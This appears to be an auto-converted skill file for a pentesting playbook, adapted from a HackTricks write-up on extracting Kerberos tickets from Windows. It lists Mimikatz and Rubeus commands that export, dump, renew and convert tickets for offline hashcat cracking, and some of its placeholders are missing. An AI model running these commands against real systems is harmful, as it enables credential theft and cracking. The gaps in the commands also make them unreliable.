---
id: challenge-harvesting-tickets-from-windows-849efd
name: Harvesting tickets from Windows
description: Mimikatz is a versatile tool that can interact with Windows security. It's used not only for extracting tickets but also for various other security-related operations.
category: misc
triggers: [harvesting tickets from windows, encoding, unknown, harvesting, tickets, windows]
tools: [file, hashcat]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-22be8cbd136e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Harvesting tickets from Windows

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-22be8cbd136e.json` (`TECH-E0FF26D30C93C409`)
**Source validation:** `imported`

## When to use

- Harvesting tickets from Windows
- encoding
- Unknown

## Steps

### 1. Mimikatz

Mimikatz is a versatile tool that can interact with Windows security. It's used not only for extracting tickets but also for various other security-related operations.

```bash
# Extracting tickets using Mimikatz
sekurlsa::tickets /export
```

### 2. Rubeus

Rubeus is a tool specifically tailored for Kerberos interaction and manipulation. It's used for ticket extraction and handling, as well as other Kerberos-related activities. When using these commands, ensure to replace placeholders like and with the actual Base64 encoded ticket and Logon ID respectively. These tools provide extensive functionality for managing tickets and interacting with the security mechanisms of Windows.

**Expected:** # Dumping all tickets using Rubeus .\Rubeus dump [IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("")) # Listing all tickets .\Rubeus.exe triage # Dumping a specific ticket by LUID .\Rubeus.exe dump /service:krbtgt /luid: /nowrap [IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("")) # Renewing a ticket .\Rubeus.exe renew /ticket: # Converting a ticket to hashcat format for offline cracking .\Rubeus.exe hash /ticket:

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
